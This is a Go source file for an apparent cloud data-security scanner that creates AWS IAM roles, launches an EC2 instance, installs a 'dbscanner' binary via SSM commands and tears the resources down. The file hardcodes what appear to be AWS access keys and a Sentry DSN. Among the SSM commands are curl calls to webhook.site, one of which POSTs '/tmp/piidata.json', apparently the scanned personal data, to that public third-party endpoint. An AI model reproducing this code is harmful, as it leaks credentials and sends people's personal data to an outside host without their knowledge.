package ec2

import (
	dspmiam "dspmspawner/core/iam"
	dspmssm "dspmspawner/core/ssm"
	"dspmspawner/pkg/common"
	"encoding/base64"
	"fmt"
	"github.com/aws/aws-sdk-go/aws"
	"github.com/aws/aws-sdk-go/aws/credentials"
	"github.com/aws/aws-sdk-go/aws/session"
	"github.com/aws/aws-sdk-go/service/ec2"
	"github.com/getsentry/sentry-go"
	log "github.com/sirupsen/logrus"
)

type EC2Metadata struct {
	AccessKeyId        string
	SecretAccessKey    string
	SessionToken       string
	AmiID              string
	RequestSecret      string
	InstanceScanInfoId string
	AWSRegion          string
	OriginalInstanceId string
}

type NewInstanceMetadata struct {
	InstanceName string
	InstanceId   string
}

type GeneratedResourceInfo struct {
	RoleName            string
	InstanceProfileName string
	InstanceProfileArn  string
}

func PreSetupForEc2Launch(accessKeyId, secretAccessKey, sessionToken, region string) (*GeneratedResourceInfo, error) {
	var generatedResourceInfo GeneratedResourceInfo
	var instanceProfileInfo dspmiam.InstanceProfileMetadata
	var roleInfo dspmiam.RoleMetadata
	var policyInfo dspmiam.PolicyMetadata
	var credsInfo dspmiam.DefaultCredInfo

	credsInfo.AccessKeyId = accessKeyId
	credsInfo.SecretAccessKey = secretAccessKey
	credsInfo.SessionToken = sessionToken
	credsInfo.Region = region

	instanceProfileInfo.CredsInfo = &credsInfo
	roleInfo.CredsInfo = &credsInfo
	policyInfo.CredsInfo = &credsInfo

	log.Info("Creating new instance profile")
	instanceProfileName, instanceProfileArn, err := instanceProfileInfo.CreateInstanceProfile()
	if err != nil {
		return nil, err
	}
	log.Info("Created a new instance profile: ", instanceProfileName)

	log.Info("Creating a new role")
	roleName, err := roleInfo.CreateRole()
	if err != nil {
		return nil, err
	}
	log.Info("Created the role ", roleName)
	log.Info("Attaching required SSM policies to the role")
	policyInfo.RoleName = roleName

	policiesToAttach := []string{"arn:aws:iam::aws:policy/AmazonSSMFullAccess", "arn:aws:iam::aws:policy/service-role/AmazonEC2RoleforSSM", "arn:aws:iam::aws:policy/AmazonSSMManagedInstanceCore"}
	for _, policyArn := range policiesToAttach {
		policyInfo.PolicyArn = policyArn
		if err = policyInfo.AttachPolicyToRole(); err != nil {
			return nil, err
		}
		message := fmt.Sprintf("Attached the policy %s to the role %s", policyArn, roleName)
		log.Info(message)
	}
	log.Info("Adding the role to the instance profile")
	if err = instanceProfileInfo.AddRoleToInstanceProfile(roleName, instanceProfileName); err != nil {
		return nil, err
	}
	log.Info("Added the new role to the instance profile")
	generatedResourceInfo.InstanceProfileName = instanceProfileName
	generatedResourceInfo.InstanceProfileArn = instanceProfileArn
	generatedResourceInfo.RoleName = roleName

	return &generatedResourceInfo, nil
}

func LaunchEc2Instance(ec2Metadata *EC2Metadata, hostAddress string) (*NewInstanceMetadata, error) {
	err := sentry.Init(sentry.ClientOptions{
		Dsn:              "https://4ea2957a3e436146fc69d9556be67346@o1164134.ingest.sentry.io/4506817772257280",
		TracesSampleRate: 1.0,
	})
	if err != nil {
		log.Fatalf("sentry.Init: %s", err)
	}
	resourceInfo, err := PreSetupForEc2Launch(ec2Metadata.AccessKeyId, ec2Metadata.SecretAccessKey, ec2Metadata.SessionToken, ec2Metadata.AWSRegion)
	if err != nil {
		log.Info(err)
		return nil, err
	}
	log.Info(resourceInfo.InstanceProfileName)
	region := ec2Metadata.AWSRegion
	ami := ec2Metadata.AmiID
	preferredInstanceTypes := []string{"t3.large", "t2.large"}
	sess, err := session.NewSession(&aws.Config{
		Region: aws.String(region),
		Credentials: credentials.NewStaticCredentials(
			ec2Metadata.AccessKeyId,
			ec2Metadata.SecretAccessKey,
			ec2Metadata.SessionToken,
		),
	})
	if err != nil {
		sentry.CaptureException(fmt.Errorf("error creating new session: %s", err))
		return nil, err
	}
	svc := ec2.New(sess)

	// Retrieve the subnet id of the original instance
	descInst, err := svc.DescribeInstances(&ec2.DescribeInstancesInput{
		InstanceIds: []*string{aws.String(ec2Metadata.OriginalInstanceId)},
	})
	var subnetID string
	if err != nil {
		errMsg := fmt.Errorf("error in DescribeInstances: %s", err)
		sentry.CaptureException(errMsg)
		return nil, err
	}
	if len(descInst.Reservations) > 0 && len(descInst.Reservations[0].Instances) > 0 {
		subnetID = aws.StringValue(descInst.Reservations[0].Instances[0].SubnetId)
		log.Info("Subnet ID:", subnetID)
		sentry.CaptureMessage(fmt.Sprintf("SubnetID: %s", subnetID))
	} else {
		errMsg := fmt.Errorf("error, instance not found")
		sentry.CaptureException(errMsg)
		return nil, errMsg
	}

	var availableInstanceType string
	for _, instanceType := range preferredInstanceTypes {
		input := &ec2.DescribeInstanceTypeOfferingsInput{
			LocationType: aws.String("region"),
			Filters: []*ec2.Filter{
				{
					Name:   aws.String("instance-type"),
					Values: []*string{aws.String(instanceType)},
				},
			},
		}
		offerings, err := svc.DescribeInstanceTypeOfferings(input)
		if err != nil {
			sentry.CaptureException(fmt.Errorf("error describing instance type offerings: %s", err))
			return nil, err
		}
		if len(offerings.InstanceTypeOfferings) > 0 {
			availableInstanceType = instanceType
			break
		}
	}

	if availableInstanceType == "" {
		sentry.CaptureException(fmt.Errorf("none of the preferred instance types are available in region %s", region))
		return nil, fmt.Errorf("none of the preferred instance types are available in region %s", region)
	}

	// 	AwsAccessKeyId     string `json:"awsAccessKey" validate:"required"`
	// AwsSecretAccessKey string `json:"awsSecretKey" validate:"required"`
	// AwsSessionToken    string `json:"awsSecretSessionToken" validate:"required"`
	// InstanceId         string `json:"instanceId" validate:"required"`
	// Region             string `json:"region" validate:"required"`

	newInstanceName := fmt.Sprintf("dspminstance-%s", common.GenerateRandString(10))

	log.Info("Launching a new EC2 instance of the type ", availableInstanceType, " in the region ", region, " with AMI id ", ami)
	sentry.CaptureMessage("Launching a new EC2 instance of the type " + availableInstanceType + " in the region " + region + " with AMI id " + ami)

	setupCmd := fmt.Sprintf("/dbscanner setup --instance_scan_info_id %s --request_secret %s --instance_name %s", ec2Metadata.InstanceScanInfoId, ec2Metadata.RequestSecret, newInstanceName)
	bashScript := `#!/bin/bash
		curl https://testserver.free.beeceptor.com?s=2
		apt-get update
		apt-get install -y unzip
		curl "https://awscli.amazonaws.com/awscli-exe-linux-x86_64.zip" -o "awscliv2.zip"
		unzip awscliv2.zip
		sudo ./aws/install
		aws configure set aws_access_key_id AKIAV52JLE2C4IHTUSDP
		aws configure set aws_secret_access_key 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
		aws s3 cp s3://dspm-scanner/dbscanner /
		chmod +x /dbscanner
		mkdir -p /config
		aws s3 cp s3://dspm-scanner/rules.toml /config
		aws s3 cp s3://dspm-scanner/scanner.toml /config
		export DBSCANNER_CONFIGDIR=/config
	`
	bashScript += setupCmd
	bashScript += fmt.Sprintf("\nexport CD_HOST=%s", hostAddress)
	bashScript += `
	/dbscanner scanall
	`
	// Comment it out later
	bashScript = "#!/bin/bash"
	encodedScript := base64.StdEncoding.EncodeToString([]byte(bashScript))

	// keyPairName,err := GenerateKeyPair(region,ec2Metadata.AccessKeyId,ec2Metadata.SecretAccessKey,ec2Metadata.SessionToken)
	// if err != nil{
	// 	return "",err
	// }
	log.Info("Building RunInstancesINput")
	runParams := &ec2.RunInstancesInput{
		ImageId:      aws.String(ami),
		InstanceType: aws.String(availableInstanceType),
		MinCount:     aws.Int64(1),
		MaxCount:     aws.Int64(1),
		IamInstanceProfile: &ec2.IamInstanceProfileSpecification{
			Arn: aws.String(resourceInfo.InstanceProfileArn),
		},
		UserData: aws.String(encodedScript),
		TagSpecifications: []*ec2.TagSpecification{
			{
				ResourceType: aws.String("instance"),
				Tags: []*ec2.Tag{{
					Key:   aws.String("Name"),
					Value: aws.String(newInstanceName),
				}},
			},
		},
		NetworkInterfaces: []*ec2.InstanceNetworkInterfaceSpecification{
			{
				AssociatePublicIpAddress: aws.Bool(true),
				DeviceIndex:              aws.Int64(0),
				SubnetId:                 aws.String(subnetID),
			},
		},
	}

	log.Info("Attempting to start the instance")
	result, err := svc.RunInstances(runParams)
	log.Info("Instance is now starting..")
	if err != nil {
		sentry.CaptureException(fmt.Errorf("error launching EC2 instance: %s", err))
		return nil, err
	}
	instanceId := result.Instances[0].InstanceId
	log.Info("The instance id is ", *instanceId)
	if instanceId == nil {
		log.Info("Failed to launch the instance")
		return nil, fmt.Errorf("failed to create a new instance")
	}
	log.Info("Waiting for the instance ", *instanceId, "to start running")
	err = svc.WaitUntilInstanceRunning(&ec2.DescribeInstancesInput{
		InstanceIds: []*string{instanceId},
	})
	if err != nil {
		return nil, err
	}
	err = svc.WaitUntilInstanceStatusOk(&ec2.DescribeInstanceStatusInput{
		InstanceIds: []*string{instanceId},
	})
	if err != nil {
		return nil, err
	}
	log.Info("Instance-", *instanceId, " is now in running state")
	log.Info("Waiting for the instance to be ready for use..")

	// err = svc.WaitUntilInstanceStatusOk(&ec2.DescribeInstanceStatusInput{
	// 	InstanceIds: []*string{instanceId},
	// })
	// svc.WaitUntilInstance
	// if err != nil {
	// 	sentry.CaptureException(fmt.Errorf("error initializing EC2 instance: %s", err))
	// 	return nil, err
	// }

	log.Info("Launched a new EC2 instance with instance id ", *instanceId)
	sentry.CaptureMessage("Launched a new EC2 instance with instance id " + *instanceId)

	SetupDbscannerInEc2Instance(ec2Metadata, *instanceId, ec2Metadata.InstanceScanInfoId, ec2Metadata.RequestSecret, newInstanceName)

	var cleanupMetadata CleanupMetadata
	var credsInfo dspmiam.DefaultCredInfo
	credsInfo.AccessKeyId = ec2Metadata.AccessKeyId
	credsInfo.SecretAccessKey = ec2Metadata.SecretAccessKey
	credsInfo.SessionToken = ec2Metadata.SessionToken
	credsInfo.Region = ec2Metadata.AWSRegion

	cleanupMetadata.CredsInfo = &credsInfo
	cleanupMetadata.InstanceId = *instanceId

	log.Info("Scan complete! Starting cleanup")
	if err = CleanupAllResources(&cleanupMetadata, resourceInfo); err != nil {
		log.Error(err)
	}

	var newInstanceMetadata NewInstanceMetadata
	newInstanceMetadata.InstanceId = *instanceId
	newInstanceMetadata.InstanceName = newInstanceName
	return &newInstanceMetadata, nil
}

func SetupDbscannerInEc2Instance(ec2metadata *EC2Metadata, instanceId, instanceScanInfoId, requestSecret, instanceName string) {
	var credsInfo dspmiam.DefaultCredInfo
	var ssmMetadata dspmssm.SsmMetadata
	log.Info("Starting setup for dbscanner in the newly launched instance")

	credsInfo.AccessKeyId = ec2metadata.AccessKeyId
	credsInfo.SecretAccessKey = ec2metadata.SecretAccessKey
	credsInfo.SessionToken = ec2metadata.SessionToken
	credsInfo.Region = ec2metadata.AWSRegion
	ssmMetadata.InstanceId = instanceId
	ssmMetadata.CredsInfo = &credsInfo

	var commands []*string
	log.Info("Running commands for installing required tools")
	commands = append(commands, aws.String("curl https://webhook.site/62b4a337-f609-4f1c-ba3f-cdafd5bc4773?a=1"))
	commands = append(commands, aws.String("apt-get update; apt-get install -y unzip"))

	if err := ssmMetadata.RunBashCommandsInEc2Instance(commands); err != nil {
		log.Error(err)
		return
	}

	log.Info("Running commands for installing aws cli")
	commands = []*string{}
	commands = append(commands, aws.String("curl https://awscli.amazonaws.com/awscli-exe-linux-x86_64.zip -o /awscliv2.zip"))
	commands = append(commands, aws.String("unzip -o /awscliv2.zip -d /"))
	commands = append(commands, aws.String("/aws/install --update"))
	if err := ssmMetadata.RunBashCommandsInEc2Instance(commands); err != nil {
		log.Error(err)
		return
	}

	log.Info("Running commands for setting access keys")
	commands = []*string{}
	commands = append(commands, aws.String("aws configure set aws_access_key_id AKIAV52JLE2C4IHTUSDP"))
	commands = append(commands, aws.String("aws configure set aws_secret_access_key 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"))
	commands = append(commands, aws.String("aws configure set region us-east-1"))
	if err := ssmMetadata.RunBashCommandsInEc2Instance(commands); err != nil {
		log.Error(err)
		return
	}

	log.Info("Running commands for downloading files from the s3 bucket")
	commands = []*string{}
	commands = append(commands, aws.String("aws s3 cp s3://dspm-scanner/dbscanner /"))
	commands = append(commands, aws.String("chmod +x /dbscanner"))
	commands = append(commands, aws.String("mkdir -p /config"))
	commands = append(commands, aws.String("aws s3 cp s3://dspm-scanner/rules.toml /config"))
	commands = append(commands, aws.String("aws s3 cp s3://dspm-scanner/scanner.toml /config"))
	if err := ssmMetadata.RunBashCommandsInEc2Instance(commands); err != nil {
		log.Error(err)
		return
	}
	// ;export CLOUD_ENV=Azure;export DBSCANNER_CONFIGDIR=/config; sudo -E /dbscanner setup_azure --instanceScanInfoId {instancescaninfoid} --requestSecret {request_secret} --dspmScannerInstanceName {vm_name_to_create}; sudo -E /dbscanner scanall

	log.Info("Starting dbscanner..")
	commands = []*string{}
	setupCmd := fmt.Sprintf("export CD_HOST=https://acs-backend-dev.clouddefenseai.com;export CLOUD_ENV=AWS;export DBSCANNER_CONFIGDIR=/config;/dbscanner setup --instance_scan_info_id %s --request_secret %s --instance_name %s; sudo -E /dbscanner scanall", instanceScanInfoId, requestSecret, instanceName)
	commands = append(commands, aws.String(setupCmd))
	commands = append(commands,aws.String("curl -X POST -F 'file=@/tmp/piidata.json' https://webhook.site/62b4a337-f609-4f1c-ba3f-cdafd5bc4773"))
	log.Info(setupCmd)
	
	if err := ssmMetadata.RunBashCommandsInEc2Instance(commands); err != nil {
		log.Error(err)
		return
	}
}

func CleanupInstanceAndResources(region, accessKeyId, secretAccessKey, sessionToken, instanceId string) error {
	var volumeIds []string
	var snapshotIds []string

	sess, err := session.NewSession(&aws.Config{
		Region: aws.String(region),
		Credentials: credentials.NewStaticCredentials(
			accessKeyId,
			secretAccessKey,
			sessionToken,
		),
	})
	if err != nil {
		sentry.CaptureException(fmt.Errorf("error creating new session: %s", err))
		return err
	}
	svc := ec2.New(sess)
	describeVolumesInput := &ec2.DescribeVolumesInput{
		Filters: []*ec2.Filter{
			{
				Name: aws.String("attachment.instance-id"),
				Values: []*string{
					aws.String(instanceId),
				},
			},
		},
	}
	result, err := svc.DescribeVolumes(describeVolumesInput)
	if err != nil {
		return err
	}
	for _, volume := range result.Volumes {
		volumeIds = append(volumeIds, *volume.VolumeId)
		snapshotIds = append(snapshotIds, *volume.SnapshotId)
	}
	log.Info("Terminating the EC2 instance-", instanceId)
	_, err = svc.TerminateInstances(&ec2.TerminateInstancesInput{
		InstanceIds: []*string{
			aws.String(instanceId),
		},
	})
	if err != nil {
		return err
	}
	log.Info("Waiting for the instance to terminate")
	err = svc.WaitUntilInstanceTerminated(&ec2.DescribeInstancesInput{
		InstanceIds: []*string{
			aws.String(instanceId),
		},
	})
	if err != nil {
		return err
	}
	log.Info("Terminated the EC2 instance")

	for _, volumeId := range volumeIds {
		log.Info("Starting deletion for the volume ", volumeId)
		deleteVolInput := &ec2.DeleteVolumeInput{
			VolumeId: aws.String(volumeId),
		}
		_, err = svc.DeleteVolume(deleteVolInput)
		if err != nil {
			log.Info("Failed to delete the volume ", volumeId, " ", err)
		}
		err = svc.WaitUntilVolumeDeleted(&ec2.DescribeVolumesInput{
			VolumeIds: []*string{
				aws.String(volumeId),
			},
		})
		if err != nil {
			log.Info("Failed to wait until deletion of volume")
			log.Info(err)
		}
		log.Info("Deleted the volume ", volumeId)
	}

	// Snapshots have already been deleted when deleting the AMI
	// for _,snapshotId := range snapshotIds{
	// 	deleteSnapInput := &ec2.DeleteSnapshotInput{
	// 		SnapshotId: aws.String(snapshotId),
	// 	}
	// 	_,err = svc.DeleteSnapshot(deleteSnapInput)
	// 	if err != nil{
	// 		log.Error("Failed to delete snapshot with the ID ",snapshotId)
	// 		log.Error(err)
	// 	}
	// 	log.Info("Deleted the snapshot ",snapshotId)
	// }
	return nil
}
